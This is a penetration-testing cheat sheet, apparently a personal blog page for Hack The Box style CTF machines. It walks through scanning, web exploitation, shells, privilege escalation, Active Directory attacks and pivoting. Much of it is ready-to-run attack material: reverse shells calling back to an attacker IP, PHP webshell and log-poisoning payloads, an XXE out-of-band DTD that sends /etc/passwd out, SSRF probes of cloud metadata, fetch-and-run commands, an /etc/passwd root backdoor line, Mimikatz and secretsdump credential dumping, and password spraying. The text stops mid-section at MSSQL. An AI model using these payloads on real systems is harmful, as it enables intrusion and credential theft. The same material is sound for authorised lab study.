+++
title = 'common'
date = 2024-08-24T16:50:47-04:00
draft = false
summary = "Common commands"
+++

# Common Commands & Techniques

---

## New Box Checklist

> A structured approach prevents tunnel vision. Work top to bottom, don't skip steps, and take notes as you go. Any credential found at any stage should immediately be tested everywhere.

### Setup
- [ ] `export IP=<target_ip>` — set once, use everywhere
- [ ] Add to `/etc/hosts` if you have a hostname: `echo "$IP <hostname>" | sudo tee -a /etc/hosts`
- [ ] Create a working directory: `mkdir -p ~/htb/<boxname>/{scans,exploits,loot}`

### Recon
- [ ] Full TCP scan: `nmap -p- -T4 --min-rate 5000 -oN scans/all-ports.nmap $IP`
- [ ] Top 100 UDP: `nmap -sU --top-ports 100 -oN scans/udp.nmap $IP`
- [ ] Targeted service scan on all open ports: `nmap -p <ports> -sCV -oN scans/targeted.nmap $IP`
- [ ] Check every service — don't skip obscure ports

### Per-Service
- [ ] **HTTP/HTTPS** — tech stack, dir fuzz, vhost discovery, check source/JS, default creds
- [ ] **SMB (445)** — anonymous shares, enum4linux, vuln scripts
- [ ] **FTP (21)** — anonymous login, writable dirs
- [ ] **SMTP (25)** — user enumeration
- [ ] **LDAP (389/636)** — anonymous bind, user/desc dump
- [ ] **NFS (2049)** — `showmount -e $IP`
- [ ] **MSSQL (1433)** — empty/default creds, xp_cmdshell
- [ ] **WinRM (5985)** — try creds with evil-winrm
- [ ] **RPC (111/135)** — `rpcclient -U "" $IP`

### Foothold Checklist
- [ ] Any creds found? → **Try everywhere immediately** (SSH, SMB, WinRM, web, DB)
- [ ] Username as password?
- [ ] Default credentials for identified service/app version?
- [ ] CVE for identified version?
- [ ] SQLi / LFI / file upload on web app?

### Post-Foothold
- [ ] Stabilize TTY (Linux) or get PowerShell (Windows)
- [ ] `whoami && id && hostname`
- [ ] Check network interfaces — more subnets = pivot opportunity
- [ ] Run LinPEAS / WinPEAS
- [ ] Check `sudo -l` (Linux) or `whoami /priv` (Windows) immediately
- [ ] Grab user flag
- [ ] Escalate to root/SYSTEM, grab root flag

---

## Terminal

### Terminator Shortcuts

| Action | Shortcut |
|--------|----------|
| Split vertically | `Ctrl+Shift+E` |
| Split horizontally | `Ctrl+Shift+O` |
| New tab | `Ctrl+Shift+T` |
| Switch pane | `Alt+Arrow` |
| Zoom pane | `Ctrl+Shift+Z` |

---

## Recon & Enumeration

> **Methodology:** Always start with a full port scan before doing anything else — don't assume only 80/443 are open. Once you have all open ports, run a targeted service/version scan. Check every service: an obscure port running an old service version is often the intended foothold. Add discovered hostnames to `/etc/hosts` and re-enumerate — HTB boxes frequently have virtual hosts that change the attack surface entirely.

### Nmap

```bash
# Full port scan (fast)
nmap -p- -T4 --min-rate 5000 -oN all-ports.nmap $IP

# Targeted scan with scripts/version detection
nmap -p <ports> -sCV -oN targeted.nmap $IP

# UDP scan (top 100) — don't skip this, SNMP/TFTP/NFS often overlooked
nmap -sU --top-ports 100 $IP

# Vuln scripts
nmap -p <ports> --script vuln $IP
```

### Add Host to /etc/hosts

```bash
echo "$IP <hostname>" | sudo tee -a /etc/hosts
```

### SMB Enumeration

> **Methodology:** Try unauthenticated access first. Readable shares often contain credentials, config files, or scripts. Even if shares look empty, check for hidden files. If you find creds anywhere, immediately retest SMB with them — SMB is a common path to lateral movement and sometimes direct admin access.

```bash
# List shares (no creds)
smbclient -L //$IP -N
smbmap -H $IP

# List shares (with creds)
smbclient -L //$IP -U 'user%password'
smbmap -H $IP -u user -p password

# Connect to share
smbclient //$IP/<share> -N

# Full enumeration
enum4linux -a $IP
enum4linux-ng $IP

# Check for EternalBlue (MS17-010)
nmap -p 445 --script smb-vuln-ms17-010 $IP
```

### FTP Enumeration

> **Methodology:** Always check anonymous login — it's common in CTFs. Download everything and look for credentials, config files, or anything web-accessible. Check if you have write access too (can you drop a webshell into a web root?).

```bash
# Check anonymous login
ftp $IP
# user: anonymous  pass: anonymous

nmap -p 21 --script ftp-anon,ftp-syst $IP
```

### SMTP Enumeration

> **Methodology:** SMTP user enumeration gives you a valid username list for password sprays, brute force, or AS-REP roasting. VRFY and EXPN are most reliable; RCPT TO works when the others are disabled. Valid usernames are often the biggest bottleneck on a box — this can unblock you.

```bash
smtp-user-enum -M VRFY -U /opt/SecLists/Usernames/xato-net-10-million-usernames.txt -t $IP
smtp-user-enum -M EXPN -U /opt/SecLists/Usernames/xato-net-10-million-usernames.txt -t $IP
smtp-user-enum -M RCPT -U /opt/SecLists/Usernames/xato-net-10-million-usernames.txt -t $IP
```

### LDAP Enumeration

> **Methodology:** LDAP on port 389/636 usually means Active Directory. Try anonymous bind first — misconfigured DCs will dump the entire directory without credentials. Even a partial dump gives you usernames for Kerbrute/AS-REP roasting. If you have creds, do a full dump and look for descriptions containing passwords (it happens).

```bash
# Anonymous bind
ldapsearch -x -H ldap://$IP -b "dc=domain,dc=local"

# Authenticated
ldapsearch -x -H ldap://$IP -D "user@domain.local" -w password -b "dc=domain,dc=local"

# Grab users
ldapsearch -x -H ldap://$IP -b "dc=domain,dc=local" "(objectClass=user)" sAMAccountName

# Look for passwords in description fields
ldapsearch -x -H ldap://$IP -b "dc=domain,dc=local" "(objectClass=user)" description
```

---

## Web

> **Methodology:** Check the tech stack first (Wappalyzer, response headers, source code). The extension you fuzz with matters — don't fuzz `.php` on a Node app. Look at source, JS files, and comments for API endpoints, credentials, and version info. Check for default credentials before spending time fuzzing. If you find a hostname or get a redirect, add it to `/etc/hosts` and check for vhosts.

### Directory & File Fuzzing

> Start with a small, fast wordlist to get the lay of the land, then go bigger on interesting paths. Always fuzz with extensions matching the tech stack. Filter by response size, not just status code — a 200 with 0 bytes is probably not useful.

```bash
# Feroxbuster (recommended — recursive by default)
feroxbuster -u http://$IP -o ferox.out -x php,html,txt \
  -w /opt/SecLists/Discovery/Web-Content/raft-small-words.txt

# ffuf
ffuf -u http://$IP/FUZZ -w /opt/SecLists/Discovery/Web-Content/raft-small-words.txt -o ffuf.out

# wfuzz - directories
wfuzz -c -z file,/opt/SecLists/Discovery/Web-Content/raft-large-directories.txt --hc 404 "$URL/FUZZ"

# wfuzz - files
wfuzz -c -z file,/opt/SecLists/Discovery/Web-Content/raft-large-files.txt --hc 404 "$URL/FUZZ"

# wfuzz - authenticated
wfuzz -c -z file,/opt/SecLists/Discovery/Web-Content/raft-medium-directories.txt \
  --hc 404 -d "PARAM=value" "$URL/FUZZ"

# Fuzz parameters (use --hh to exclude a byte length for non-existent params)
wfuzz -c -z file,/opt/SecLists/Discovery/Web-Content/burp-parameter-names.txt \
  --hh 0 "$URL?FUZZ=test"
```

### VHost Discovery

> **Methodology:** If the box has a hostname, there are probably more. Run vhost discovery early. Filter on the default response size (`-fs`). Found vhosts go in `/etc/hosts`. A dev/staging/admin vhost often has weaker security than the main app.

```bash
ffuf -w /opt/SecLists/Discovery/DNS/subdomains-top1million-5000.txt:FUZZ \
  -u http://$IP -H 'Host: FUZZ.domain.htb' -fs <default_size>
```

### SQL Injection (sqlmap)

> **Methodology:** Try a single quote `'` manually first — if you get a DB error you likely have SQLi. Use Burp to capture the request then pass it to sqlmap with `-r`. Don't dump everything at once — enumerate DBs, pick the interesting one, then enumerate tables. Skip `information_schema`. Look for users/passwords/config tables.

```bash
# Basic scan
sqlmap -u "$URL?param=value" --batch

# With request file (from Burp) — most reliable method
sqlmap -r request.txt --batch

# Enumerate then dump
sqlmap -u "$URL?param=value" --batch --dbs
sqlmap -u "$URL?param=value" --batch -D <db> --tables
sqlmap -u "$URL?param=value" --batch -D <db> -T <table> --dump

# With cookie
sqlmap -u "$URL" --cookie="PHPSESSID=abc123" --batch

# Try harder (more techniques, slower)
sqlmap -r request.txt --batch --level=5 --risk=3
```

### LFI

> **Methodology:** If you find a parameter that includes files (e.g. `?page=about`), test for LFI with `../../../etc/passwd`. If basic traversal is filtered, try encoding (`%2e%2e%2f`), double encoding, or null bytes. Once you confirm LFI, go for log files to escalate to RCE via log poisoning. Check `/proc/self/environ` and application config files for creds.

```bash
# Quick test
curl "http://$IP/index.php?page=../../../../etc/passwd"

# Fuzz LFI paths
wfuzz -c -z file,/opt/SecLists/Fuzzing/LFI/LFI-Jhaddix.txt "$URL?param=FUZZ"

# Common files worth reading
/etc/passwd
/etc/shadow
/proc/self/environ
/proc/self/cmdline
/var/log/apache2/access.log
/var/log/nginx/access.log
/var/log/auth.log
/var/www/html/config.php   # adjust path to app

# PHP wrappers (bypass restrictions / read PHP source)
php://filter/convert.base64-encode/resource=index.php
php://input
```

### Log Poisoning (via LFI)

> **Methodology:** Requires LFI to a readable log file. Poison the log by injecting PHP into a field that gets logged (User-Agent header, or the request line itself for access logs). The code executes when you include the log via LFI. Apache access and auth logs are the most common targets.

```bash
# 1. Inject PHP into the log (User-Agent method is stealthier)
curl -s "http://$IP/" -A "<?php passthru(\$_GET['cmd']); ?>"

# Or via netcat for the request line
nc -nv $IP 80
GET /<?php passthru($_GET['cmd']);?>

# 2. Trigger via LFI
curl "http://$IP/index.php?page=/var/log/apache2/access.log&cmd=id"
curl "http://$IP/index.php?page=/var/log/auth.log&cmd=id"
```

### PHP Code Execution Snippets

```php
<?php passthru($_GET['cmd']); ?>
<?php system($_GET['cmd']); ?>
<?php shell_exec($_GET['cmd']); ?>
<?php exec($_GET['cmd']); ?>
```

### WordPress

> **Methodology:** Identify WordPress with `wpscan` or by browsing to `/wp-login.php` and `/wp-json/wp/v2/users`. Enumerate users, plugins, and themes — vulnerable plugins are the most common attack vector. If you get valid creds, log into the dashboard and edit a theme file (404.php works well) to get RCE.

```bash
# Enumerate users, vulnerable themes/plugins
wpscan --url $URL --api-token <token> -e u,vt,vp

# Brute force login
wpscan --url $URL --password-attack wp-login -U users.txt -P /usr/share/wordlists/rockyou.txt

# RCE via theme editor: Appearance > Theme Editor > 404.php
# Add: <?php system($_GET['cmd']); ?>
# Trigger: http://$URL/wp-content/themes/<theme>/404.php?cmd=id
```

### Nikto

```bash
nikto -h $URL -p $PORT
```

---

## Shell

### TTY Stabilization

> **Methodology:** Do this immediately after getting a shell — before you do anything else. A raw shell will get killed by `sudo`, `vi`, or `Ctrl+C`. The `stty raw -echo` step is critical and easy to forget. If the shell dies, you'll need to start over. Check your terminal's stty rows/cols first with `stty -a` on your Kali machine.

```bash
# Step 1: spawn PTY
python3 -c 'import pty;pty.spawn("/bin/bash")'
# or
script /dev/null -c bash

# Step 2: background the shell
Ctrl+Z

# Step 3: fix terminal settings
stty raw -echo; fg

# Step 4: fix env
export TERM=xterm-256color
export SHELL=bash
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

# Match rows/cols to your terminal (run `stty -a` on YOUR machine first)
stty rows 50 columns 200
```

### Reverse Shells

> **Methodology:** Start with bash, then try python/python3, then nc. If the target is Windows, PowerShell or msfvenom are most reliable. Always check what's available on the target first (`which python3 nc bash`). Use port 443 or 80 if outbound filtering is suspected — these are less likely to be blocked than 4444.

```bash
# Listener
nc -lvnp 4444

# Bash
bash -c 'bash -i >& /dev/tcp/<KALI_IP>/4444 0>&1'
# URL-encoded version (for web exploits):
bash%20-c%20'bash+-i+>%26+/dev/tcp/<KALI_IP>/4444+0>%261'

# Python
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<KALI_IP>",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'

# Netcat (if -e is supported)
nc <KALI_IP> 4444 -e /bin/bash

# Netcat (without -e)
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc <KALI_IP> 4444 > /tmp/f

# PowerShell reverse shell
powershell -NoP -NonI -W Hidden -Exec Bypass -Command "& {$client = New-Object System.Net.Sockets.TCPClient('<KALI_IP>',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()}"
```

### MSFvenom Payloads

> **Methodology:** Use stageless payloads (`shell_reverse_tcp`) when you don't have a Metasploit handler running. Use staged (`shell/reverse_tcp`) when you do. Match the architecture — a 32-bit payload on a 64-bit target will fail silently.

```bash
# Linux ELF
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<KALI_IP> LPORT=4444 -f elf -o shell.elf

# Windows EXE
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<KALI_IP> LPORT=4444 -f exe -o shell.exe

# PHP webshell
msfvenom -p php/reverse_php LHOST=<KALI_IP> LPORT=4444 -f raw -o shell.php

# ASP
msfvenom -p windows/shell_reverse_tcp LHOST=<KALI_IP> LPORT=4444 -f asp -o shell.asp
```

### File Transfer — Linux (Serving Files from Kali)

```bash
# Python HTTP server (run in the directory containing your files)
python3 -m http.server 80

# Fetch on target
wget http://<KALI_IP>/file
curl http://<KALI_IP>/file -o file
```

### File Transfer — Windows

> **Methodology:** `iwr` and `WebClient` are most reliable. `certutil` is a useful fallback if PowerShell is locked down. Drop files to `C:\Windows\Tasks` or `C:\ProgramData` — these are usually writable without admin. Avoid Desktop/Downloads as they may be monitored or restricted.

```bash
# PowerShell (various methods)
iwr -Uri http://<KALI_IP>/file -OutFile file
(New-Object Net.WebClient).DownloadFile('http://<KALI_IP>/file','file')
certutil.exe -urlcache -f http://<KALI_IP>/$file $file

# Execution policy bypass
powershell.exe -ExecutionPolicy Bypass -NoLogo -NonInteractive -NoProfile -File script.ps1

# Download multiple files (multi_dl.ps1)
$base = "http://<KALI_IP>/"
$files = @("file1.exe", "file2.txt")
$dest = "C:\Windows\Tasks"
foreach ($f in $files) {
    Invoke-WebRequest -Uri ($base + $f) -OutFile (Join-Path $dest $f)
    Write-Host "Downloaded $f"
}
```

### Netcat File Transfer

```bash
# Receiver (run first)
nc -lvnp 1234 > received_file

# Sender
nc <IP> 1234 < file_to_send
```

---

## Brute Force

> **Methodology:** Try default credentials before running a full wordlist — it's faster and surprisingly effective. Prioritize `rockyou.txt` for passwords; `xato-net-10-million-usernames.txt` for usernames. Be mindful of lockout policies on real engagements; on HTB boxes this is rarely an issue. For web forms, capture the request in Burp first to get the exact parameter names and failure string.

### Hydra

```bash
# SSH with user:pass list
hydra -C /opt/SecLists/Passwords/Default-Credentials/ssh-betterdefaultpasslist.txt ssh://$IP

# SSH with known user
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://$IP

# FTP
hydra -C /opt/SecLists/Passwords/Default-Credentials/ftp-betterdefaultpasslist.txt ftp://$IP

# PostgreSQL
hydra -C /opt/SecLists/Passwords/Default-Credentials/postgres-betterdefaultpasslist.txt postgres://$IP

# MySQL
hydra -C /opt/SecLists/Passwords/Default-Credentials/mysql-betterdefaultpasslist.txt mysql://$IP

# HTTP POST form
hydra -l $USER -P /usr/share/wordlists/rockyou.txt $IP \
  http-post-form "<endpoint>:<params>:F=<failure_string>"
```

---

## Password Cracking

> **Methodology:** Identify the hash type first — don't guess. `hash-identifier` or [hashes.com](https://hashes.com/en/tools/hash_identifier) are reliable. Start with `rockyou.txt` straight, then add rules (`best64` is a good first rule). If rockyou fails, try `d3ad0ne` or `OneRuleToRuleThemAll`. For AD hashes (NetNTLMv2, Kerberoast), cracking is usually faster on a host machine with a GPU.

### Hashcat

```bash
# Identify hash type
hash-identifier <hash>

# Common modes
hashcat -m 0     hash.txt rockyou.txt   # MD5
hashcat -m 100   hash.txt rockyou.txt   # SHA1
hashcat -m 1800  hash.txt rockyou.txt   # sha512crypt (Linux $6$)
hashcat -m 1000  hash.txt rockyou.txt   # NTLM
hashcat -m 5600  hash.txt rockyou.txt   # NetNTLMv2
hashcat -m 13100 hash.txt rockyou.txt   # Kerberoast (TGS-REP)
hashcat -m 18200 hash.txt rockyou.txt   # AS-REP Roast

# With rules (try if rockyou alone fails)
hashcat -m 0 hash.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# Show cracked
hashcat -m 0 hash.txt --show
```

### John the Ripper

```bash
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
john hash.txt --show

# Convert formats before cracking
ssh2john id_rsa > id_rsa.hash
zip2john protected.zip > zip.hash
gpg2john secret.gpg > gpg.hash
```

---

## Linux Privilege Escalation

> **Methodology:** Run LinPEAS first for a broad sweep, but don't just skim the output — read it. The order of priority: `sudo -l` (fastest win), SUID binaries (check gtfobins), writable cron scripts, writable service files, capabilities, and NFS. Kernel exploits are a last resort since they can crash the box. Always check what's running as root with `pspy` — scheduled tasks are a common privesc path that static enum misses.

### Automated Tools

```bash
# LinPEAS (recommended — run from Kali HTTP server)
curl http://<KALI_IP>/linpeas.sh | bash

# LinEnum
wget http://<KALI_IP>/LinEnum.sh -O /tmp/le.sh && chmod +x /tmp/le.sh && /tmp/le.sh

# pspy (monitor processes in real-time without root — great for catching cronjobs)
./pspy64
```

### Manual Enumeration

```bash
# Who am I / what groups
whoami && id

# Fastest potential win — check sudo first
sudo -l

# SUID/GUID binaries — check each at gtfobins.github.io
find / -perm -u=s -type f 2>/dev/null
find / -perm -g=s -type f 2>/dev/null

# Linux capabilities
getcap -r / 2>/dev/null

# Writable directories
find / -writable -type d 2>/dev/null

# Cronjobs — look for scripts you can write to
cat /etc/crontab
ls -lah /etc/cron*
crontab -l

# Running processes (look for root-owned scripts/services)
ps aux | grep root --color=auto

# Network connections — internal services on 127.0.0.1 are often exploitable
ss -antup

# OS / arch (for kernel exploit research)
cat /etc/os-release && uname -a

# Installed packages — look for outdated versions with known CVEs
dpkg -l

# Sensitive files
ls -la /etc/passwd /etc/shadow /etc/sudoers 2>/dev/null
find / -name "id_rsa" -o -name "*.key" 2>/dev/null | grep -v proc

# Grep for passwords in web root and config files
grep -rni "password\|passwd\|secret\|key" /var/www/html 2>/dev/null

# Mountable volumes — NFS with no_root_squash is an instant win
cat /etc/fstab && mount && lsblk

# Writable /etc/passwd (rare but instant root)
echo 'hax:$(openssl passwd -1 password):0:0:root:/root:/bin/bash' >> /etc/passwd

# Kernel exploits (last resort — can destabilize the box)
uname -r
# Research: https://github.com/mzet-/linux-exploit-suggester
```

---

## Windows Enumeration & Privilege Escalation

> **Methodology:** Run WinPEAS first. Key manual checks: `whoami /priv` (look for SeImpersonatePrivilege → Potato attacks), `icacls` on service binaries (writable = replace binary), unquoted service paths, AlwaysInstallElevated registry keys. On Domain-joined machines, also check if you can reach a DC and what domain groups your user is in.

### Basic Enumeration

```cmd
systeminfo
systeminfo | findstr /b /C:"OS Name" /C:"OS Version"
wmic qfe get Caption,Description

whoami
whoami /priv
whoami /groups

net users
net user <username>
net localgroup
net localgroup administrators

# Find passwords in files
findstr /si password *.txt *.ini *.config *.xml

# Check for AlwaysInstallElevated (both must be 1 for exploit)
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

# Unquoted service paths
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows"
```

### Automated Tools

```bash
# WinPEAS
iwr http://<KALI_IP>/winPEAS.exe -OutFile C:\Windows\Tasks\wp.exe; .\wp.exe

# PowerUp
iex (iwr http://<KALI_IP>/PowerUp.ps1 -UseBasicParsing); Invoke-AllChecks
```

### Token Impersonation (SeImpersonatePrivilege)

> If `whoami /priv` shows `SeImpersonatePrivilege`, use a Potato attack for near-guaranteed SYSTEM.

```bash
# PrintSpoofer (Windows 10/Server 2019+)
.\PrintSpoofer.exe -i -c cmd

# GodPotato (works on most modern Windows)
.\GodPotato.exe -cmd "cmd /c whoami"

# JuicyPotato (older Windows — need to find a valid CLSID for the OS version)
.\JuicyPotato.exe -l 1337 -p cmd.exe -t * -c {CLSID}
```

### CrackMapExec

```bash
# Auth check with password
crackmapexec smb $IP -u administrator -p <password>

# Auth check with NTLM hash (pass-the-hash)
crackmapexec smb $IP -u administrator -H <ntlm_hash>

# Spray credentials across a subnet
crackmapexec smb 10.10.10.0/24 -u users.txt -p passwords.txt --continue-on-success

# Execute command
crackmapexec smb $IP -u administrator -p <password> -x "whoami"

# Other protocols
crackmapexec winrm $IP -u user -p pass
crackmapexec mssql $IP -u user -p pass
```

### Lateral Movement

```bash
# PsExec (requires admin + SMB — noisy, creates a service)
python3 psexec.py administrator:<password>@$IP
python3 psexec.py administrator@$IP -hashes :<ntlm_hash>

# WMIExec (stealthier — no service install)
python3 wmiexec.py administrator:<password>@$IP

# Evil-WinRM (WinRM port 5985 — cleanest shell)
evil-winrm -i $IP -u administrator -p <password>
evil-winrm -i $IP -u administrator -H <ntlm_hash>
```

### Credential Dumping

```bash
# Mimikatz
privilege::debug
token::elevate
sekurlsa::logonpasswords
lsadump::sam
lsadump::secrets
lsadump::cache

# Secretsdump (remote with password)
python3 secretsdump.py administrator:<password>@$IP

# Secretsdump (remote with hash — pass-the-hash)
python3 secretsdump.py administrator@$IP -hashes :<ntlm_hash>

# Secretsdump (local SAM/SYSTEM files)
python3 secretsdump.py -sam SAM -system SYSTEM LOCAL
```

---

## Active Directory

> **Methodology:** Build a user list first (LDAP anon bind, SMTP enum, Kerbrute). With a user list, try AS-REP roasting (no creds needed). If you have valid creds, run Kerberoasting and BloodHound. BloodHound is the most important tool here — it visualizes the entire attack path. Query for shortest path to DA and work backwards. Common paths: GenericWrite/GenericAll ACEs, DCSync rights, WriteDACL, AdminTo edges.

### Kerbrute (User Enumeration / Password Spray)

```bash
# Enumerate valid users (no creds needed)
kerbrute userenum -d domain.local --dc $IP \
  /opt/SecLists/Usernames/xato-net-10-million-usernames.txt

# Password spray (use a single password to avoid lockouts)
kerbrute passwordspray -d domain.local --dc $IP users.txt <password>
```

### AS-REP Roasting

> Targets accounts with "Do not require Kerberos preauthentication" set. No credentials needed.

```bash
python3 GetNPUsers.py domain.local/ -usersfile users.txt -no-pass -dc-ip $IP
hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt
```

### Kerberoasting

> Targets service accounts with SPNs set. Requires any valid domain user account.

```bash
python3 GetUserSPNs.py domain.local/user:password -dc-ip $IP -request
hashcat -m 13100 tgs.hash /usr/share/wordlists/rockyou.txt
```

### BloodHound

```bash
# Collect data remotely (from Kali with creds)
bloodhound-python -d domain.local -u user -p pass -c All -ns $IP

# Or on-target with SharpHound
SharpHound.exe -c All

# Start neo4j + BloodHound
sudo neo4j start
bloodhound

# Key queries to run:
# - Shortest Paths to Domain Admins
# - Find Principals with DCSync Rights
# - Users with Most Local Admin Rights
# - Shortest Path from Owned Principals
```

---

## Tunneling & Port Forwarding

> **Methodology:** If SSH is available, use it — it's the simplest and most stable option. For agent-based pivoting (no SSH on target), use Chisel or Ligolo-ng. Always confirm your tunnel is working before running tools through it (`curl http://<internal_ip>` through proxychains). Ligolo-ng is faster than Chisel for sustained use — worth setting up on complex networks.

### SSH Tunneling

```bash
# Local forward — access a remote port as if it's local
# Example: reach an internal web app at remote:8080 via localhost:8080
ssh -L 8080:127.0.0.1:8080 user@$IP

# Dynamic SOCKS proxy — route any tool through the target
ssh -D 1080 user@$IP
# Configure /etc/proxychains.conf: socks5 127.0.0.1 1080
proxychains nmap -sT -Pn -p 80,443,8080 <internal_ip>

# Remote forward — expose your Kali port on the remote host
# Useful for reverse shells through a pivot
ssh -R 4444:127.0.0.1:4444 user@$IP
```

### Chisel

```bash
# Kali (server)
./chisel server --reverse --port 443

# Target (client) — SOCKS proxy
./chisel client <KALI_IP>:443 R:socks

# Target (client) — single port forward
./chisel client <KALI_IP>:443 R:8080:127.0.0.1:8080

# Then route through proxychains
proxychains nmap -sT -Pn -p 80,443,8080 <internal_ip>
```

### Ligolo-ng (faster alternative to chisel)

```bash
# Kali (proxy)
./proxy -selfcert

# Target (agent)
./agent -connect <KALI_IP>:11601 -ignore-cert

# In ligolo console
session        # pick the session
start          # start the tunnel

# Add a route on Kali for the internal subnet
sudo ip route add <target_subnet>/24 dev ligolo

# Now tools work natively — no proxychains needed
nmap -sCV <internal_ip>
```

---

## Credential Reuse

> **Methodology:** Any credential found — in a config file, database, memory dump, or cracked hash — should be immediately tested everywhere. This is one of the highest-yield habits in CTFs. People reuse passwords, and services often share credentials. Do this before spending time on deeper exploitation.

### Reuse Checklist

When you find a username/password or hash, test it against:

- [ ] SSH: `ssh user@$IP`
- [ ] SMB: `crackmapexec smb $IP -u user -p pass`
- [ ] WinRM: `evil-winrm -i $IP -u user -p pass`
- [ ] FTP: `ftp $IP`
- [ ] Web login panels (try the same creds)
- [ ] Database (MySQL, MSSQL, PostgreSQL)
- [ ] Other users on the same box (password reuse between accounts)

### Password Mutation

If a base password is known (e.g. company name or username), try common patterns:

```
Password1 / Password123 / Password!
<Season><Year>  →  Summer2024, Winter2023!
<Company>2024 / <Company>@2024
<username>  (password = username)
<username>123 / <username>!
```

```bash
# Generate a mutation wordlist from a base word
hashcat --stdout base.txt -r /usr/share/hashcat/rules/best64.rule > mutated.txt
```

---

## Web — Additional Attacks

### File Upload Bypass

> **Methodology:** Upload a benign file first to understand what's allowed. Then attempt to bypass filters layer by layer — extension blacklist, MIME type check, magic bytes check. Once you get a file uploaded, confirm it's executable (not just stored). Look for the upload path in source or JS.

```bash
# Extension bypasses (try each)
shell.php5
shell.phtml
shell.phar
shell.shtml
shell.PHP          # capital letters
shell.php.jpg      # double extension (depends on server config)
shell.php%00.jpg   # null byte (older PHP)

# MIME type bypass
# Change Content-Type header to: image/jpeg or image/png

# Magic bytes bypass — prepend GIF header to PHP file
echo -e 'GIF89a;\n<?php system($_GET["cmd"]); ?>' > shell.php.gif

# Confirm execution
curl "http://$IP/uploads/shell.php?cmd=id"
```

### XXE (XML External Entity)

> **Methodology:** Any endpoint that accepts XML is a candidate. Test by injecting an entity that reads a local file. If the response reflects the content, you have XXE. If not, try blind XXE via out-of-band (OOB) — host a DTD on your Kali box and watch for callbacks. XXE can also pivot to SSRF by pointing the entity at internal URLs.

```xml
<!-- Basic file read -->
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>

<!-- SSRF via XXE — probe internal services -->
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "http://127.0.0.1:8080/">
]>
<root>&xxe;</root>

<!-- Blind OOB — host evil.dtd on Kali: python3 -m http.server 80 -->
<!-- evil.dtd contents:
<!ENTITY % data SYSTEM "file:///etc/passwd">
<!ENTITY % out "<!ENTITY exfil SYSTEM 'http://<KALI_IP>/?d=%data;'>">
%out;
-->
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY % remote SYSTEM "http://<KALI_IP>/evil.dtd">
  %remote;
]>
<root>&exfil;</root>
```

```bash
# Watch for OOB callbacks
python3 -m http.server 80
# or
sudo responder -I tun0
```

### SSRF (Server-Side Request Forgery)

> **Methodology:** Look for parameters that take a URL or hostname (`url=`, `path=`, `dest=`, `redirect=`, `uri=`). Test with your own Kali IP first to confirm callbacks, then probe internal services (127.0.0.1, 169.254.169.254). SSRF can expose internal admin panels, cloud metadata, or services not reachable externally.

```bash
# Confirm SSRF — check for callback on Kali
python3 -m http.server 80
curl "http://$IP/api?url=http://<KALI_IP>/"

# Probe internal services
curl "http://$IP/api?url=http://127.0.0.1/"
curl "http://$IP/api?url=http://127.0.0.1:8080/"
curl "http://$IP/api?url=http://127.0.0.1:22/"    # banner grab

# Cloud metadata endpoints
curl "http://$IP/api?url=http://169.254.169.254/latest/meta-data/"            # AWS
curl "http://$IP/api?url=http://metadata.google.internal/computeMetadata/v1/" # GCP
curl "http://$IP/api?url=http://169.254.169.254/metadata/v1/"                 # DigitalOcean

# Bypass filters
http://127.1/          # short form of 127.0.0.1
http://0/              # resolves to 127.0.0.1 on Linux
http://[::1]/          # IPv6 localhost
http://127.0.0.1.nip.io/  # DNS-based bypass
```

### IDOR (Insecure Direct Object Reference)

> **Methodology:** Anywhere the app references a user-specific resource by a predictable identifier is worth testing. Change the ID to another user's. Try: incrementing integers, GUIDs (harder but try swapping with another account), hashed IDs (decode with base64/MD5 lookup), and object IDs in POST bodies and headers — not just URLs.

```bash
# Common places to look
GET /api/user/1/profile          → try /api/user/2/profile
GET /download?file_id=100        → try file_id=99, file_id=1
POST body: {"user_id": "1234"}   → change to another user's ID

# If IDs look like MD5/base64, decode and re-encode a different value
echo -n "1" | md5sum
echo -n "admin" | base64
```

---

## NFS Enumeration

> **Methodology:** NFS on port 2049 is a common privesc path. Check exports — if `no_root_squash` is set on a share, you can mount it from Kali as root and create a SUID binary. Even without `no_root_squash`, readable shares can contain credentials or sensitive files.

```bash
# Enumerate exports
showmount -e $IP
nmap -p 111,2049 --script nfs-ls,nfs-showmount,nfs-statfs $IP

# Mount a share
sudo mkdir /mnt/nfs
sudo mount -t nfs $IP:/share /mnt/nfs -o nolock
ls -la /mnt/nfs

# Privesc via no_root_squash
# On Kali (as root):
cp /bin/bash /mnt/nfs/bash
chmod +s /mnt/nfs/bash
# On target:
/tmp/bash -p   # (adjust path to where the share is mounted on target)

# Check /etc/exports for misconfiguration
cat /etc/exports
# Dangerous: /share *(rw,no_root_squash)
```

---

## MSSQL Exploitation

> **Methodology:** MSSQL (port 1433) often has weak or default credentials. Once in, `xp_cmdshell` gives OS command execution. If it's disabled (it usually is), you can enable it if you have `sa` or sysadmin rights. Check for linked servers — they can chain into a domain compromise. MSSQL running as a service account with `SeImpersonatePrivilege` → Potato attack for SYSTEM.

```bash
# Enumerate
